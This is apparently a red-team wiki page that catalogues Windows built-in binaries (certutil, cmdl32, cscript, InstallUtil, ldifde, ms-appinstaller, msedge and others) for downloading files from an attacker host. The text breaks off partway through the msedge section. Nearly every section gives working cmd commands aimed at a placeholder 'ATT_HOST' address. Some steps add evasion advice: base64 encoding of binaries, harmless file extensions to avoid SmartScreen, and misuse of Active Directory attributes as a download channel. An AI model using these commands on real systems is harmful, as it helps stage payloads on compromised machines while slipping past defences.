# File Download ➔ Windows ➔ cmd

**OVERVIEW**:
| Name | HTTP | HTTPS | Self-Signed X.509 | Max file size |
| :--- | :---: | :---: | :---: | :--- |
| [`certoc.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#certocexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :x: | **10 KB** |
| [`certutil.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd/_edit#certutilexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **10 MB** |
| [`cmdl32.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#cmdl32exe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :x: | **200 MB** |
| [`ConfigSecurityPolicy.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#configsecuritypolicyexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :x: | **200 MB** |
| [`cscript.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#cscriptexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`curl.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#curlexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`hh.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#hhexe-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`IMEWDBLD.EXE`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#imewdbldexe-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`InstallUtil.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#installutilexe-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`ldifde.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#ldifdeexe-http) | :heavy_check_mark: | :x: | N/A | **200 MB** |
| [`ms-appinstaller` protocol](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#ms-appinstaller-protocol-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **10 KB** |
| [`msedge.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#msedgeexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`mshta.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#mshtaexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`PresentationHost.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#presentationhostexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`regsvr32.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#regsvr32exe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :heavy_check_mark: | **200 MB** |
| [`xwizard.exe`](https://github.com/lighthouseitsecurity/barabbas/wiki/DL_-_Win_-_cmd#xwizardexe-http-https) | :heavy_check_mark: | :heavy_check_mark: | :x: | **200 MB** |

**(identify supported options - Windows - file download - cmd)**

```
@ECHO OFF & ECHO [*] cmd - file download - available options & FOR %i IN (certoc.exe certutil.exe cmdl32.exe ConfigSecurityPolicy.exe cscript.exe curl.exe hh.exe IMEWDBLD.EXE InstallUtil.exe ldifde.exe msedge.exe mshta.exe PresentationHost.exe regsvr32.exe xwizard.exe) DO @ECHO OFF & ECHO    [*] %i & dir /s /b C:\*%i & ECHO. & @ECHO ON
```

## `certoc.exe` (HTTP; HTTPS)

TESTED ON: Windows Server 2022 (21H2)

**NOTES**:
  * tool modifies content of downloaded file
    * prepends text to start of file `GetCACaps: (`
    * appends text to end of file `)`
    * adds extra newlines
  * seems to work only with text files (not further tested)
    * useful for scenarios which require downloading scripts (e.g. PowerShell)
    * workaround: base64-encode target file ➔ download as text file (containing one line (b64 string)) ➔ base64-decode it
  * HTTPS NOT working with self-signed X.509 certificate (importing to certificate store not working; not further analyzed)

### (HTTP/HTTPS)

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_10KB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open cmd session**

*(open command prompt)*

**3. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_10KB
```

**4. [CLIENT] download base64-encoded file**

```
certoc.exe -GetCACAPS http://%ATT_HOST%:%ATT_PORT%/%RFILE%.b64 >> %CD%\%RFILE%.b64
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] base64-decode file**

*(remove added code (prepended; appended))*

```
certutil.exe -decode %CD%\%RFILE%.b64 %CD%\%RFILE%
del %CD%\%RFILE%.b64 && certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_certoc_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_certoc_-_2-2.jpg">
  </kbd>
</p>

## `certutil.exe` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)

TESTED ON: Windows 10 (22H2)

**NOTES**:
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server
  * upon download, tool will output an error which can be ignored (i.e. file intact)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_10MB
```

**3. [CLIENT] download file**

```
certutil.exe -urlcache -f http://%ATT_HOST%:%ATT_PORT%/%RFILE% %CD%\%RFILE% && certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_certutil_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_certutil_-_2-2.jpg">
  </kbd>
</p>

## `cmdl32.exe` (HTTP; HTTPS)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * target file location specified as value of `UpdateUrl` parameter in configuration file (e.g. `UpdateUrl=https://getsamplefiles.com/download/txt/sample-1.txt`)
  * downloaded file will be stored in `%TMP%` (changed to newly created/current directory), as `VPNXXXX.tmp` (`X` = random number or letter)
  * HTTPS NOT working with self-signed X.509 certificate (importing to certificate store not working; not further analyzed)

### (HTTP)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] create download directory**

```
mkdir download && cd download
icacls.exe %CD% /deny %USERNAME%:(OI)(CI)(DE,DC)
```

**4. [CLIENT] create configuration file (named `config`)**

```
ECHO [Connection Manager] > config
ECHO CMSFile=config >> config
ECHO ServiceName=WindowsUpdate >> config
ECHO TunnelFile=config >> config
ECHO [Settings] >> config
ECHO UpdateUrl=http://%ATT_HOST%:%ATT_PORT%/%RFILE% >> config
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] download file**

```
set TMP=%CD% && cmdl32.exe /vpn /lan %CD%\config
```

*(wait for file to download)*

```
dir /b VPN* > fn.txt && set /p LFILE=<fn.txt
certutil.exe -hashfile %LFILE% MD5
```

**6. [CLIENT] cleanup**

```
icacls.exe %TMP% /grant %USERNAME%:(OI)(CI)(DE,DC) && del /s /q *.* && cd .. && rmdir /s /q download
icacls.exe %CD% /grant %USERNAME%:(OI)(CI)(DE,DC)
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cmdl32_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cmdl32_-_2-2.jpg">
  </kbd>
</p>

## `ConfigSecurityPolicy.exe` (HTTP; HTTPS)

TESTED ON: Windows 10 (22H2)

**NOTES**:
  * downloaded file saved in `%LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\<RANDOM-8-CHAR-DIRECTORY>`
  * HTTPS NOT working with self-signed X.509 certificate (importing to certificate store not working; not further analyzed)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
"C:\Program Files\Windows Defender\ConfigSecurityPolicy.exe" http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

**NOTE**: if using HTTPS, replace `http` with `https`

*(wait for file to download)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ConfigSecurityPolicy_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ConfigSecurityPolicy_-_2-2.jpg">
  </kbd>
</p>

## `cscript.exe` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cscript](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cscript)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * support for various scripting languages:
    * JavaScript
    * VBScript
    * etc (not further analyzed)
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (JavaScript - HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] create download script**

```
echo var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1"); > wget.js
echo WinHttpReq.Open("GET", WScript.Arguments(0), /*async=*/false); >> wget.js
echo WinHttpReq.Send(); >> wget.js
echo BinStream = new ActiveXObject("ADODB.Stream"); >> wget.js
echo BinStream.Type = 1; >> wget.js
echo BinStream.Open(); >> wget.js
echo BinStream.Write(WinHttpReq.ResponseBody); >> wget.js
echo BinStream.SaveToFile(WScript.Arguments(1)); >> wget.js
```

**4. [CLIENT] download file**

```
cscript.exe wget.js http://%ATT_HOST%:%ATT_PORT%/%RFILE% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cscript_-_js_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cscript_-_js_-_2-2.jpg">
  </kbd>
</p>

### (VBScript - HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200KB
```

**3. [CLIENT] create download script**

```
echo strUrl = WScript.Arguments.Item(0) > wget.vbs 
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs 
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs 
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs 
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs 
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs 
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs 
echo Err.Clear >> wget.vbs 
echo Set http = Nothing >> wget.vbs 
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs 
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs 
echo If http Is Nothing Then Set http = CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs 
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs 
echo http.Open "GET", strURL, False >> wget.vbs 
echo http.Send >> wget.vbs 
echo varByteArray = http.ResponseBody >> wget.vbs 
echo Set http = Nothing >> wget.vbs 
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs 
echo strData = "" >> wget.vbs 
echo strBuffer = "" >> wget.vbs 
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs 
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs 
echo Next >> wget.vbs 
echo ts.Close >> wget.vbs
```

**4. [CLIENT] download file**

```
cscript.exe wget.vbs http://%ATT_HOST%:%ATT_PORT%/%RFILE% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cscript_-_vbs_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_cscript_-_vbs_-_2-2.jpg">
  </kbd>
</p>

## `curl.exe` (HTTP; HTTPS)

[https://ss64.com/nt/curl.html](https://ss64.com/nt/curl.html)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTE**: HTTPS working with self-signed X.509 certificate
  * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
  * its `Common Name` field must contain, either:
    * DNS resolvable hostname
    * IP address of web server

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
curl.exe http://%ATT_HOST%:%ATT_PORT%/%RFILE% -o %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_curl_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_curl_-_2-2.jpg">
  </kbd>
</p>

## `hh.exe` (HTTP)

[https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/about-the-html-help-executable-program](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/htmlhelp/about-the-html-help-executable-program)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTE**: HTTPS does not seem to work (unrelated to validity of X.509 certificate; not further analyzed)

### (HTTP)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
hh.exe http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

*(save file to current directory)*

```
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: two popup windows appear:
  * HTML Help
    * do not close
  * File Download dialog
    * select where to save file and confirm download
      * close both windows upon completion

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_hh_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_hh_-_2-2.jpg">
  </kbd>
</p>

## `IMEWDBLD.EXE` (HTTP)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * upon download, an error popup window will appear, which can be ignored (i.e. file successfully downloaded)
  * downloaded file saved in one of following directories:
    * `%LOCALAPPDATA%\Microsoft\Windows\INetCache\<RANDOM-8-CHAR-DIRECTORY>`
    * `%LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\<RANDOM-8-CHAR-DIRECTORY>`
  * HTTPS does not seem to work (unrelated to validity of X.509 certificate; not further analyzed)

### (HTTP)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
C:\Windows\System32\IME\SHARED\IMEWDBLD.EXE http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

*(wait for file to download)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_IMEWDBLD_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_IMEWDBLD_-_2-2.jpg">
  </kbd>
</p>

## `InstallUtil.exe` (HTTP)

[https://learn.microsoft.com/en-us/dotnet/framework/tools/installutil-exe-installer-tool](https://learn.microsoft.com/en-us/dotnet/framework/tools/installutil-exe-installer-tool)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * upon download, an error popup window will appear, which can be ignored (i.e. file successfully downloaded)
  * downloaded file saved in `%LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\<RANDOM-8-CHAR-DIRECTORY>`
  * HTTPS does not seem to work (unrelated to validity of X.509 certificate; not further analyzed)

### (HTTP)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

*(wait for file to download)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\IE\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_InstallUtil_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_InstallUtil_-_2-2.jpg">
  </kbd>
</p>

## `ldifde.exe` (HTTP)

[https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-R2-and-2012/cc731033(v=ws.11)](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-R2-and-2012/cc731033\(v=ws.11\))

TESTED ON: Windows Server 2022 (21H2; AD Domain Services role)

**NOTES**:
  * target OS requirements:
    * Server: AD Domain Services role
    * Desktop: AD LDS role
  * modifies running Active Directory configuration - DO NOT USE IN PRODUCTION ENVIRONMENT
    * saves downloaded file (base64-encoded) under specified attribute (`thumbnailPhoto` used here) of specified AD object (`CN=Guest,CN=Users,DC=TECH,DC=LOCAL` used here)
  * will not work if configuration file (`config.ldf`) structure not correct
    * no space between `:` and `<` characters under `thumbnailPhoto` attribute
    * not ended with `-` character
  * also possible to use other attributes (e.g. `jpegphoto`; replace all instances of `thumbnailPhoto` in configuration file)
  * upon download, an error popup window will appear, which can be ignored (i.e. file successfully downloaded)
  * downloaded file saved in `C:\Users\%USERNAME%\AppData\Local\Packages\Microsoft.DesktopAppInstaller_8wekyb3d8bbwe\AC\INetCache\<RANDOM-8-CHAR-DIRECTORY>`
  * HTTPS does not seem to work (unrelated to validity of X.509 certificate; not further analyzed)

### (HTTP)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] export all objects from Active Directory**

```
ldifde.exe -f ADExport.ldf
```

**4. [CLIENT] analyze exported objects/find suitable AD object (e.g. domain user account)**

```
type ADExport.ldf | findstr.exe /c:"dn: CN=Guest,"
```

**5. [CLIENT] create LDF configuration file (named `config.ldf`)**

```
ECHO dn: CN=Guest,CN=Users,DC=TECH,DC=LOCAL > config.ldf
ECHO changetype: modify >> config.ldf
ECHO replace: thumbnailPhoto >> config.ldf
ECHO thumbnailPhoto:^< http://%ATT_HOST%:%ATT_PORT%/%RFILE% >> config.ldf
ECHO - >> config.ldf
```

**NOTE**: modify values as required

**6. [CLIENT] update running Active Directory configuration with specified changes - download file**

```
ldifde.exe -i -f config.ldf
```

*(wait for file to download)*

**7. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b %LOCALAPPDATA%\Microsoft\Windows\INetCache\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**8. [CLIENT] cleanup - update config file (named `config.ldf`)**

```
ECHO dn: CN=Guest,CN=Users,DC=TECH,DC=LOCAL > config.ldf
ECHO changetype: modify >> config.ldf
ECHO delete: thumbnailPhoto >> config.ldf
ECHO - >> config.ldf
```

**NOTE**: modify values as required

**9. [CLIENT] cleanup - update running Active Directory configuration with specified changes - revert changes**

```
ldifde.exe -i -f config.ldf
```

**10. [CLIENT] cleanup - confirm changes**

```
ldifde.exe -f ADExport.ldf
type ADExport.ldf | findstr.exe /c:"thumbnailPhoto"
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ldifde_-_1-3.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ldifde_-_2-3.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ldifde_-_3-3.jpg">
  </kbd>
</p>

## `ms-appinstaller` protocol (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows/msix/app-installer/installing-windows10-apps-web#protocol-activation-scheme](https://learn.microsoft.com/en-us/windows/msix/app-installer/installing-windows10-apps-web#protocol-activation-scheme)

TESTED ON: Windows 10 (22H2)

### (HTTP/HTTPS)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_10KB
```

**3. [CLIENT] download file**

```
start ms-appinstaller://?source=http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

**NOTE**: if using HTTPS, replace `http` with `https`

*(wait for file to download; do NOT close popup window until instructed)*

**4. [CLIENT] move target file to current directory**

```
if /I "%RFILE:.=%" neq "%RFILE%" (for /f "tokens=1 delims=." %a in ("%RFILE%") do (echo %a) > fn.txt) else (echo %RFILE% > fn.txt)
set /p FN=<fn.txt && del fn.txt && dir /s /b C:\Users\%USERNAME%\AppData\Local\Packages\Microsoft.DesktopAppInstaller_8wekyb3d8bbwe\AC\INetCache\ | findstr /r "%FN%" > fnp.txt
set /p FNP=<fnp.txt && del fnp.txt
move %FNP% %CD%\%RFILE%
certutil.exe -hashfile %CD%\%RFILE% MD5
```

*(close popup window)*

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ms-appinstaller_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_ms-appinstaller_-_2-2.jpg">
  </kbd>
</p>

## `msedge.exe` (HTTP; HTTPS)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

### (with Edge GUI popup - HTTP/HTTPS)

**NOTES**:
  * Edge will popup and download the file
    * file will be downloaded to Edge's download directory
  * to avoid SmartScreen triggering, user harmless file extension (e.g. `.txt`, `.zip`; not further tested)
  * HTTPS working with self-signed X.509 certificate (accept it when Edge pops up)

**1. [CLIENT] open cmd session**

*(open command prompt)*

**2. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_200MB
```

**3. [CLIENT] download file**

```
"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" http://%ATT_HOST%:%ATT_PORT%/%RFILE%
```

*(move file from download directory to current directory)*

```
certutil.exe -hashfile %CD%\%RFILE% MD5
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_msedge_-_GUI_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/cmd/barabbas_-_client_-_win_-_dl_-_cmd_-_msedge_-_GUI_-_2-2.jpg">
  </kbd>
</p>

### (without Edge GUI - HTTP/HTTPS)

**NOTES**:
  * append `.html` extension to target file
    * base64-encode binaries
  * Edge will silently download the file
    * no Edge GUI popup window
    * file will be downloaded to current directory
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_10MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64.html;
```

**2. [CLIENT] open cmd session**

*(open command prompt)*

**3. [CLIENT] specify file transfer parameters**

```
set ATT_HOST=192.168.5.11
set ATT_PORT=80
set ATT_PATH=/
set RFILE=testfile_10MB
```

**4. [CLIENT] download base64-encoded file**

```
